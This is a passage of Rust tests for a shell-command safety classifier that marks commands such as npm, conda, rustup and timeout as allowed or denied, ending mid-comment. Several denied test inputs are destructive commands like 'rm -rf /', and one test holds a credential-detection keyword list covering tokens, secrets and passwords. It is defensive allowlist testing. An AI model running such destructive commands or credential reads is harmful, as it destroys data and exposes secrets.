    assert_eq!(dispatch_spec(&toks(&["git", "help", "commit", "--verbose"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

// FirstArgFilter (first_arg field)

#[test]
fn first_arg_exact_match() {
    let spec = load_one(
        r#"
            [[command]]
            name = "npm"
            bare_flags = ["--help", "--version", "-V", "-h"]

            [[command.sub]]
            name = "run"
            first_arg = ["test"]
            level = "SafeRead"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["npm", "run", "test"]), &spec), Verdict::Allowed(SafetyLevel::SafeRead),);
}

#[test]
fn first_arg_glob_match() {
    let spec = load_one(
        r#"
            [[command]]
            name = "npm"

            [[command.sub]]
            name = "run"
            first_arg = ["test", "test:*"]
            level = "SafeRead"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["npm", "run", "test:unit"]), &spec), Verdict::Allowed(SafetyLevel::SafeRead),);
    assert_eq!(dispatch_spec(&toks(&["npm", "run", "test:integration"]), &spec), Verdict::Allowed(SafetyLevel::SafeRead),);
}

#[test]
fn first_arg_rejects_non_matching() {
    let spec = load_one(
        r#"
            [[command]]
            name = "npm"

            [[command.sub]]
            name = "run"
            first_arg = ["test", "test:*"]
            level = "SafeRead"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["npm", "run", "build"]), &spec), Verdict::Denied,);
    assert_eq!(dispatch_spec(&toks(&["npm", "run", "start"]), &spec), Verdict::Denied,);
}

#[test]
fn first_arg_rejects_bare() {
    let spec = load_one(
        r#"
            [[command]]
            name = "npm"

            [[command.sub]]
            name = "run"
            first_arg = ["test"]
            level = "SafeRead"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["npm", "run"]), &spec), Verdict::Denied,);
}

#[test]
fn first_arg_allows_help() {
    let spec = load_one(
        r#"
            [[command]]
            name = "npm"

            [[command.sub]]
            name = "run"
            first_arg = ["test"]
            level = "SafeRead"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["npm", "run", "--help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["npm", "run", "-h"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn first_arg_glob_does_not_match_partial() {
    let spec = load_one(
        r#"
            [[command]]
            name = "npm"

            [[command.sub]]
            name = "run"
            first_arg = ["test:*"]
            level = "SafeRead"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["npm", "run", "test"]), &spec), Verdict::Denied,);
    assert_eq!(dispatch_spec(&toks(&["npm", "run", "testing"]), &spec), Verdict::Denied,);
}

// RequireAny

#[test]
fn require_any_with_required_flag() {
    let spec = load_one(
        r#"
            [[command]]
            name = "conda"
            bare_flags = ["--help", "--version", "-V", "-h"]

            [[command.sub]]
            name = "config"
            bare = false
            require_any = ["--show", "--show-sources"]
            standalone = ["--help", "--json", "--quiet", "--show", "--show-sources", "--verbose", "-h", "-q", "-v"]
            valued = ["--env", "--file", "--name", "--prefix", "-f", "-n", "-p"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["conda", "config", "--show"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["conda", "config", "--show-sources"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["conda", "config", "--show", "--json"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn require_any_without_required_flag() {
    let spec = load_one(
        r#"
            [[command]]
            name = "conda"

            [[command.sub]]
            name = "config"
            bare = false
            require_any = ["--show", "--show-sources"]
            standalone = ["--help", "--json", "--show", "--show-sources", "-h"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["conda", "config", "--json"]), &spec), Verdict::Denied,);
    assert_eq!(dispatch_spec(&toks(&["conda", "config"]), &spec), Verdict::Denied,);
}

#[test]
fn require_any_allows_help() {
    let spec = load_one(
        r#"
            [[command]]
            name = "conda"

            [[command.sub]]
            name = "config"
            bare = false
            require_any = ["--show"]
            standalone = ["--help", "--show", "-h"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["conda", "config", "--help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["conda", "config", "-h"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn require_any_rejects_unknown_flags() {
    let spec = load_one(
        r#"
            [[command]]
            name = "conda"

            [[command.sub]]
            name = "config"
            bare = false
            require_any = ["--show"]
            standalone = ["--help", "--show", "-h"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["conda", "config", "--show", "--evil"]), &spec), Verdict::Denied,);
}

#[test]
fn require_any_with_eq_syntax() {
    let spec = load_one(
        r#"
            [[command]]
            name = "tool"

            [[command.sub]]
            name = "sub"
            bare = false
            require_any = ["--mode"]
            standalone = ["--help"]
            valued = ["--mode"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["tool", "sub", "--mode=check"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn require_any_rejects_unlisted_extra_flags() {
    let spec = load_one(
        r#"
            [[command]]
            name = "conda"

            [[command.sub]]
            name = "config"
            bare = false
            require_any = ["--show", "--show-sources"]
            standalone = ["--help", "--show", "--show-sources", "-h"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["conda", "config", "--show", "--set"]), &spec), Verdict::Denied,);
}

#[test]
fn require_any_short_eq_does_not_satisfy() {
    let spec = load_one(
        r#"
            [[command]]
            name = "tool"

            [[command.sub]]
            name = "sub"
            bare = false
            require_any = ["--show", "-s"]
            standalone = ["--help", "--show", "-h", "-s"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["tool", "sub", "-s=foo"]), &spec), Verdict::Denied,);
}

#[test]
fn require_any_short_in_combined_satisfies() {
    let spec = load_one(
        r#"
            [[command]]
            name = "tool"
            bare = false
            require_any = ["-z"]
            standalone = ["-z", "-v", "-n", "-h", "--help"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["tool", "-zv", "host", "80"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["tool", "-nvz", "host", "80"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["tool", "-nv", "host", "80"]), &spec), Verdict::Denied,);
}

#[test]
fn require_any_long_eq_satisfies() {
    let spec = load_one(
        r#"
            [[command]]
            name = "tool"

            [[command.sub]]
            name = "sub"
            bare = false
            require_any = ["--show", "-s"]
            valued = ["--show"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["tool", "sub", "--show=all"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn require_any_does_not_accept_bare_help() {
    let spec = load_one(
        r#"
            [[command]]
            name = "tool"

            [[command.sub]]
            name = "sub"
            bare = false
            require_any = ["--show"]
            standalone = ["--help", "--show", "-h"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["tool", "sub", "--help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["tool", "sub", "-h"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["tool", "sub", "help"]), &spec), Verdict::Denied,);
}

// WriteFlagged

#[test]
fn write_flagged_base_level() {
    let spec = load_one(
        r#"
            [[command]]
            name = "sk"

            [[command.sub]]
            name = "run"
            write_flags = ["--history"]
            standalone = ["--help", "-h"]
            valued = ["--history", "--query", "-q"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["sk", "run", "-q", "test"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn write_flagged_with_write_flag() {
    let spec = load_one(
        r#"
            [[command]]
            name = "sk"

            [[command.sub]]
            name = "run"
            write_flags = ["--history"]
            standalone = ["--help"]
            valued = ["--history", "--query"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["sk", "run", "--history", "/tmp/h"]), &spec), Verdict::Allowed(SafetyLevel::SafeWrite),);
}

#[test]
fn write_flagged_with_eq_syntax() {
    let spec = load_one(
        r#"
            [[command]]
            name = "sk"

            [[command.sub]]
            name = "run"
            write_flags = ["--history"]
            valued = ["--history"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["sk", "run", "--history=/tmp/h"]), &spec), Verdict::Allowed(SafetyLevel::SafeWrite),);
}

// DelegateAfterSeparator

#[test]
fn delegate_after_separator_safe() {
    let spec = load_one(
        r#"
            [[command]]
            name = "mise"

            [[command.sub]]
            name = "exec"
            delegate_after = "--"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["mise", "exec", "--", "echo", "hello"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn delegate_after_separator_unsafe() {
    let spec = load_one(
        r#"
            [[command]]
            name = "mise"

            [[command.sub]]
            name = "exec"
            delegate_after = "--"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["mise", "exec", "--", "rm", "-rf", "/"]), &spec), Verdict::Denied,);
}

#[test]
fn delegate_after_separator_no_separator() {
    let spec = load_one(
        r#"
            [[command]]
            name = "mise"

            [[command.sub]]
            name = "exec"
            delegate_after = "--"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["mise", "exec", "echo"]), &spec), Verdict::Denied,);
}

// DelegateSkip

#[test]
fn delegate_skip_safe() {
    let spec = load_one(
        r#"
            [[command]]
            name = "rustup"

            [[command.sub]]
            name = "run"
            delegate_skip = 2
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["rustup", "run", "stable", "echo", "hello"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn delegate_skip_unsafe() {
    let spec = load_one(
        r#"
            [[command]]
            name = "rustup"

            [[command.sub]]
            name = "run"
            delegate_skip = 2
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["rustup", "run", "stable", "rm", "-rf"]), &spec), Verdict::Denied,);
}

#[test]
fn delegate_skip_no_inner() {
    let spec = load_one(
        r#"
            [[command]]
            name = "rustup"

            [[command.sub]]
            name = "run"
            delegate_skip = 2
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["rustup", "run", "stable"]), &spec), Verdict::Denied,);
}

#[test]
fn delegate_skip_checks_every_skipped_word_against_its_shape() {
    let spec = load_one(
        r#"
            [[command]]
            name = "tool"

            [[command.sub]]
            name = "run"
            delegate_skip = 3
            positional_shape = "toolchain-name"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["tool", "run", "a", "b", "echo", "hi"]), &spec), Verdict::Allowed(SafetyLevel::Inert));
    assert_eq!(dispatch_spec(&toks(&["tool", "run", "/x", "b", "echo", "hi"]), &spec), Verdict::Denied);
    assert_eq!(dispatch_spec(&toks(&["tool", "run", "a", "/x", "echo", "hi"]), &spec), Verdict::Denied);
}

#[test]
fn a_shape_on_a_delegate_that_skips_nothing_fails_the_build() {
    assert_rejected(
        r#"
            [[command]]
            name = "tool"

            [[command.sub]]
            name = "run"
            delegate_skip = 1
            positional_shape = "toolchain-name"
        "#,
        "positional_shape needs delegate_skip of 2 or more",
    );
}

#[test]
fn a_flag_value_shape_holds_both_spellings_of_the_flag() {
    let spec = load_one(
        r#"
            [[command]]
            name = "tool"
            flag_value_shapes = { "--toolchain" = "toolchain-name" }

            [[command.sub]]
            name = "show"
            level = "Inert"
            valued = ["--toolchain"]
        "#,
    );
    let inert = Verdict::Allowed(SafetyLevel::Inert);
    assert_eq!(dispatch_spec(&toks(&["tool", "show", "--toolchain", "stable"]), &spec), inert);
    assert_eq!(dispatch_spec(&toks(&["tool", "show", "--toolchain=stable"]), &spec), inert);
    assert_eq!(dispatch_spec(&toks(&["tool", "show"]), &spec), inert);
    assert_eq!(dispatch_spec(&toks(&["tool", "show", "--toolchain", "/x"]), &spec), Verdict::Denied);
    assert_eq!(dispatch_spec(&toks(&["tool", "show", "--toolchain=/x"]), &spec), Verdict::Denied);
    assert_eq!(dispatch_spec(&toks(&["tool", "show", "--toolchain"]), &spec), Verdict::Denied);
}

#[test]
fn a_flag_value_shape_names_a_known_shape_and_a_long_flag() {
    for (table, why) in
        [(r#"{ "--toolchain" = "nope" }"#, "unknown flag_value_shapes shape"), (r#"{ "-t" = "toolchain-name" }"#, "only long flags")]
    {
        assert_rejected(&format!("[[command]]\nname = \"tool\"\nflag_value_shapes = {table}\n"), why);
    }
}

// Aliases

#[test]
fn alias_dispatch() {
    let specs = load_toml(
        r#"
            [[command]]
            name = "grep"
            aliases = ["egrep"]
            bare = false
            standalone = ["-r"]
        "#,
        "test",
    )
    .expect("valid test definition");
    let registry = build_registry(specs);
    let spec = registry.get("egrep").expect("alias registered");
    assert_eq!(dispatch_spec(&toks(&["egrep", "-r", "pattern"]), spec), Verdict::Allowed(SafetyLevel::Inert),);
}

// Custom handler reference

#[test]
fn custom_handler_returns_denied_by_default() {
    let spec = load_one(
        r#"
            [[command]]
            name = "unwired"
            handler = "unwired"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["unwired", "http://example.com"]), &spec), Verdict::Denied,);
}

// Structured with wrapper (global flag stripping)

#[test]
fn structured_wrapper_strips_flags() {
    let spec = load_one(
        r#"
            [[command]]
            name = "jj"
            bare_flags = ["--help", "--version", "-h"]
            [command.wrapper]
            standalone = ["--no-pager", "--quiet"]
            valued = ["--color", "-R"]

            [[command.sub]]
            name = "log"
            standalone = ["--help", "-h"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["jj", "--no-pager", "log"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["jj", "--color", "auto", "log"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["jj", "-R", "/repo", "--quiet", "log"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn structured_wrapper_still_dispatches_subs() {
    let spec = load_one(
        r#"
            [[command]]
            name = "jj"
            bare_flags = ["--help", "-h"]
            [command.wrapper]
            standalone = ["--no-pager"]

            [[command.sub]]
            name = "log"

            [[command.sub]]
            name = "diff"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["jj", "log"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["jj", "diff"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["jj", "push"]), &spec), Verdict::Denied,);
}

#[test]
fn structured_wrapper_bare_flags_still_work() {
    let spec = load_one(
        r#"
            [[command]]
            name = "jj"
            bare_flags = ["--help", "--version", "-h"]
            [command.wrapper]
            standalone = ["--no-pager"]

            [[command.sub]]
            name = "log"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["jj", "--help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["jj", "--version"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn structured_wrapper_combined_short_cluster() {
    let spec = load_one(
        r#"
            [[command]]
            name = "toolbox"
            bare_flags = ["--help", "-h"]
            [command.wrapper]
            standalone = ["--verbose", "-v"]

            [[command.sub]]
            name = "list"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["toolbox", "-vv", "list"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["toolbox", "-vvv", "list"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["toolbox", "-vx", "list"]), &spec), Verdict::Denied,);
}

#[test]
fn structured_wrapper_bare_flag_after_wrapper() {
    let spec = load_one(
        r#"
            [[command]]
            name = "toolbox"
            bare_flags = ["--help", "-h"]
            [command.wrapper]
            standalone = ["--verbose", "-v"]
            valued = ["--log-level"]

            [[command.sub]]
            name = "list"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["toolbox", "--verbose", "--help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["toolbox", "--help", "--verbose"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["toolbox", "--log-level", "info", "--help", "-v"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["toolbox", "--help", "stray"]), &spec), Verdict::Denied,);
}

#[test]
fn structured_wrapper_rejects_unknown_sub() {
    let spec = load_one(
        r#"
            [[command]]
            name = "jj"
            [command.wrapper]
            standalone = ["--no-pager"]

            [[command.sub]]
            name = "log"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["jj", "--no-pager", "push"]), &spec), Verdict::Denied,);
}

#[test]
fn structured_wrapper_eq_syntax() {
    let spec = load_one(
        r#"
            [[command]]
            name = "jj"
            [command.wrapper]
            valued = ["--color"]

            [[command.sub]]
            name = "log"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["jj", "--color=auto", "log"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn structured_no_wrapper_unchanged() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"
            bare_flags = ["--help"]

            [[command.sub]]
            name = "test"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo", "test"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["cargo", "--help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

// Wrapper (delegate inner command)

#[test]
fn wrapper_delegates_safe_inner() {
    let spec = load_one(
        r#"
            [[command]]
            name = "timeout"
            [command.wrapper]
            valued = ["--signal", "--kill-after", "-s", "-k"]
            standalone = ["--preserve-status"]
            positional_skip = 1
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["timeout", "30", "echo", "hello"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn wrapper_rejects_unsafe_inner() {
    let spec = load_one(
        r#"
            [[command]]
            name = "timeout"
            [command.wrapper]
            positional_skip = 1
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["timeout", "30", "rm", "-rf", "/"]), &spec), Verdict::Denied,);
}

#[test]
fn wrapper_skips_flags_then_delegates() {
    let spec = load_one(
        r#"
            [[command]]
            name = "timeout"
            [command.wrapper]
            valued = ["--signal", "-s", "--kill-after", "-k"]
            standalone = ["--preserve-status"]
            positional_skip = 1
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["timeout", "-s", "KILL", "60", "echo", "hello"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(
        dispatch_spec(&toks(&["timeout", "--preserve-status", "120", "git", "status"]), &spec),
        Verdict::Allowed(SafetyLevel::Inert),
    );
}

#[test]
fn wrapper_no_inner_denied() {
    let spec = load_one(
        r#"
            [[command]]
            name = "timeout"
            [command.wrapper]
            positional_skip = 1
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["timeout", "30"]), &spec), Verdict::Denied,);
}

#[test]
fn wrapper_bare_ok() {
    let spec = load_one(
        r#"
            [[command]]
            name = "env"
            [command.wrapper]
            valued = ["--unset", "-u"]
            standalone = ["--ignore-environment", "-i"]
            bare_ok = true
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["env"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn wrapper_bare_not_ok() {
    let spec = load_one(
        r#"
            [[command]]
            name = "time"
            [command.wrapper]
            standalone = ["-p"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["time"]), &spec), Verdict::Denied,);
}

#[test]
fn wrapper_with_separator() {
    let spec = load_one(
        r#"
            [[command]]
            name = "dotenv"
            [command.wrapper]
            valued = ["-c", "-e", "-f", "-v"]
            separator = "--"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["dotenv", "-f", ".env", "--", "git", "status"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn wrapper_simple_no_flags() {
    let spec = load_one(
        r#"
            [[command]]
            name = "time"
            [command.wrapper]
            standalone = ["-p"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["time", "git", "log"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["time", "-p", "git", "log"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn wrapper_nested_delegation() {
    let spec = load_one(
        r#"
            [[command]]
            name = "nice"
            [command.wrapper]
            valued = ["-n", "--adjustment"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["nice", "-n", "10", "cargo", "test"]), &spec), Verdict::Allowed(SafetyLevel::SafeRead),);
}

#[test]
fn pure_wrapper_bare_flags_are_inert_only_alone() {
    let spec = load_one(
        r#"
            [[command]]
            name = "timeout"
            bare_flags = ["--help", "-h", "--version"]
            [command.wrapper]
            standalone = ["--preserve-status"]
            valued = ["--signal", "-s"]
            positional_skip = 1
        "#,
    );
    assert!(matches!(spec.kind, DispatchKind::Wrapper { .. }), "a wrapper with no subs stays a wrapper");
    assert_eq!(dispatch_spec(&toks(&["timeout", "--help"]), &spec), Verdict::Allowed(SafetyLevel::Inert));
    assert_eq!(dispatch_spec(&toks(&["timeout", "-h"]), &spec), Verdict::Allowed(SafetyLevel::Inert));
    assert_eq!(dispatch_spec(&toks(&["timeout", "--version"]), &spec), Verdict::Allowed(SafetyLevel::Inert));
    assert_eq!(dispatch_spec(&toks(&["timeout", "--help", "--version"]), &spec), Verdict::Allowed(SafetyLevel::Inert));
    assert_eq!(dispatch_spec(&toks(&["timeout", "-h", "--version"]), &spec), Verdict::Allowed(SafetyLevel::Inert));
    assert_eq!(dispatch_spec(&toks(&["timeout", "--help", "rm", "-rf", "x"]), &spec), Verdict::Denied);
    assert_eq!(dispatch_spec(&toks(&["timeout", "--version", "5", "ls"]), &spec), Verdict::Denied);
    assert_eq!(dispatch_spec(&toks(&["timeout", "--help", "--preserve-status"]), &spec), Verdict::Denied);
    assert_eq!(dispatch_spec(&toks(&["timeout", "--preserve-status", "--help"]), &spec), Verdict::Denied);
    assert_eq!(dispatch_spec(&toks(&["timeout", "5", "echo", "hi"]), &spec), Verdict::Allowed(SafetyLevel::Inert));
    assert_eq!(dispatch_spec(&toks(&["timeout", "--preserve-status", "5", "echo", "hi"]), &spec), Verdict::Allowed(SafetyLevel::Inert));
    assert_eq!(dispatch_spec(&toks(&["timeout"]), &spec), Verdict::Denied);
    let doc = spec.to_command_doc();
    assert!(doc.description.contains("- Recursively validates the inner command."));
    assert!(doc.description.contains("- Allowed standalone flags: --help, -h, --version"), "{}", doc.description);
    assert_eq!(spec.kind.flag_next_words("--preserve-status", None), Some(crate::value_rules::NextWords::None));
    assert_eq!(spec.kind.flag_next_words("--help", None), Some(crate::value_rules::NextWords::None));
    assert_eq!(spec.kind.flag_next_words("--nonexistent", None), None);

    let plain_wrapper = load_one(
        r#"
            [[command]]
            name = "nice"
            [command.wrapper]
            valued = ["-n"]
        "#,
    );
    let plain_doc = plain_wrapper.to_command_doc();
    assert!(plain_doc.description.contains("- Recursively validates the inner command."));
    assert!(!plain_doc.description.contains("- Allowed standalone flags:"), "{}", plain_doc.description);
}

#[test]
fn flat_toolchain_selector_rejects_incompatible_command_shapes() {
    let valid = load_one(
        r#"
            [[command]]
            name = "rustc"
            standalone = ["--version"]
            [command.wrapper]
            toolchain_selector = true
        "#,
    );
    assert!(matches!(valid.kind, DispatchKind::Policy { ref policy, .. } if policy.toolchain_selector));

    let pure_wrapper = load_one(
        r#"
            [[command]]
            name = "wrap"
            [command.wrapper]
            toolchain_selector = true
        "#,
    );
    assert!(matches!(pure_wrapper.kind, DispatchKind::Wrapper { .. }));

    for extra in ["first_arg = [\"status\"]", "write_flags = [\"-w\"]", "require_any = [\"--version\"]"] {
        let src =
            format!("[[command]]\nname = \"bad\"\nstandalone = [\"--version\"]\n{extra}\n[command.wrapper]\ntoolchain_selector = true\n");
        assert!(load_toml(&src, "test").is_err(), "{extra} must fail to combine with flat toolchain_selector");
    }
}

// Multiple commands in one file

#[test]
fn multiple_commands() {
    let specs = load_toml(
        r#"
            [[command]]
            name = "cat"
            bare = true
            standalone = ["-n"]

            [[command]]
            name = "head"
            bare = false
            valued = ["-n"]
        "#,
        "test",
    )
    .expect("valid test definition");
    assert_eq!(specs.len(), 2);
    assert_eq!(specs[0].name, "cat");
    assert_eq!(specs[1].name, "head");
}

// Edge cases

#[test]
fn valued_flag_at_end_without_value() {
    let spec = load_one(
        r#"
            [[command]]
            name = "grep"
            bare = false
            valued = ["--max-count"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["grep", "--max-count"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn bare_dash_as_stdin() {
    let spec = load_one(
        r#"
            [[command]]
            name = "grep"
            bare = false
            standalone = ["-r"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["grep", "pattern", "-"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn tolerate_unknown_long_eq_form() {
    let spec = load_one(
        r#"
            [[command]]
            name = "echo"
            bare = true
            tolerate_unknown_long = true
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["echo", "--foo=bar"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn tolerate_unknown_long_with_max() {
    let spec = load_one(
        r#"
            [[command]]
            name = "echo"
            bare = true
            tolerate_unknown_long = true
            max_positional = 2
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["echo", "--a", "--b"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["echo", "--a", "--b", "--c"]), &spec), Verdict::Denied,);
}

#[test]
fn tolerate_unknown_short_denies_unknown_double_dash() {
    // The whole point of the narrow split: short-tolerance does not
    // accept --unknown.
    let spec = load_one(
        r#"
            [[command]]
            name = "echo"
            bare = true
            tolerate_unknown_short = true
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["echo", "--evil"]), &spec), Verdict::Denied,);
    // Single-dash long words still pass.
    assert_eq!(dispatch_spec(&toks(&["echo", "-help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

// Integration: TOML registry rejects unknown flags

/// Whether `spec` is governed by the grep hook at runtime, **following an alias to its
/// canonical** — an alias entry carries `behavior: None` but `name = <canonical>`, so an alias
/// of grep (`egrep`/`fgrep`/`rgrep`) inherits the same pattern-lenient exemption grep itself
/// earns, exactly as the runtime does (it canonicalizes before the behavior lookup). Keyed on
/// `BehaviorHook::Grep` SPECIFICALLY, not `hook.is_some()`, so a future hook variant is not
/// auto-exempted — it fails the deny-unknown sweeps until consciously vetted.
fn is_grep_hook(spec: &CommandSpec) -> bool {
    TOML_REGISTRY
        .get(&spec.name)
        .unwrap_or(spec)
        .behavior
        .as_ref()
        .is_some_and(|b| b.hook == Some(crate::registry::types::BehaviorHook::Grep))
}

/// Credential-exposure ratchet (the `vault read` failure mode): a sub whose NAME reads/exposes
/// credential material must be `profile = "credential-read"`/`"credential-mint"`, or be
/// GRANDFATHERED with a reason (confirmed NOT an exposure). This is the guard that would have
/// caught `vault read` — it makes the class a finite, enforced worklist for the every-command
/// re-research: the grandfather set only SHRINKS, and a NEW smelling sub fails the build.
#[test]
fn credential_smelling_subs_are_classified_or_grandfathered() {
    use super::types::{DispatchKind, SubSpec};
    fn smells(name: &str) -> bool {
        let n = name.to_ascii_lowercase();
        // Unambiguous credential-material tokens. NOTE (#3): a bare "key" is deliberately EXCLUDED —
        // it is too noisy (keyring/keyvault/keyspace/key-handle are benign) to enforce as a ratchet.
        // Key-material reads that don't hit these tokens (az `account keys`, `admin-key`) are caught
        // instead by the STRUCTURAL layer (credential subgroups excluded when nesting, per the
        // reference sweep) — a name heuristic can't be the whole story. See
        // docs/design/behavioral-taxonomy-archetypes.md (credential detection).
        ["token", "secret", "password", "credential", "private-key", "access-key", "apikey", "connection-string", "auth-string"]
            .iter()
            .any(|p| n.contains(p))
    }
    // Post-batch-0 worklist. Only SHRINKS as re-research classifies each; a NEW smelling sub that
    // is neither here nor profile=credential-* FAILS the build. (`aws export-credentials`,
    // `security find-*-password`, `gcloud auth print-*-token`, `vault read` are now
    // profile=credential-read and no longer here.)
    const GRANDFATHERED: &[(&str, &str)] = &[
        // (a) CONFIRMED NOT an exposure — permanent, with reason:
        ("caddy", "hash-password"),           // bcrypt-hashes an input; exposes no stored secret
        ("platform", "auth:api-token-login"), // logs in USING a supplied token (consumes, ≠ exposes)
        ("upsun", "auth:api-token-login"),    // same — token-based login, not a credential read
        ("please", "static:recache-token"),   // Laravel: regenerates a cache token (mutate, no read)
        ("rails", "secret"),                  // GENERATES a random secret_key_base (like openssl rand)
        ("rake", "secret"),                   // same generator via rake
        ("koyeb", "secret"),                  // group; secrets are write-only, get/list = metadata
        ("koyeb", "secrets"),                 // alias of the above
        ("wrangler", "secret"),               // group; CF secrets are write-only, `list` = names only
        ("clever", "tokens"),                 // group; `create` is candidate (denied), rest = metadata
        ("dcli", "credentials"),              // `dcli team credentials` = team credential-SHARING audit
        //   metadata; does NOT reveal vault secret values (docs)
        ("supabase", "secrets"), // group; `secrets list` = name + SHA-256 DIGEST only
        //   (mgmt API never returns plaintext, verified); set/unset = mutate
        // (b) GROUP NAME contains a credential word, but its value-reading action is now CLOSED by
        //     narrowing the first_arg glob (Batch 1 restructures into explicit sub-subs):
        // aws secretsmanager (Batch 1): the describe-*/list-* glob became explicit sub-subs, so
        // the metadata reads are now visible to this guard by name. Each is confirmed by the API
        // reference to return METADATA only — the value requires GetSecretValue, which is
        // profiled credential-read (as is batch-get-secret-value). The group name stays listed
        // because it, too, merely contains a credential word.
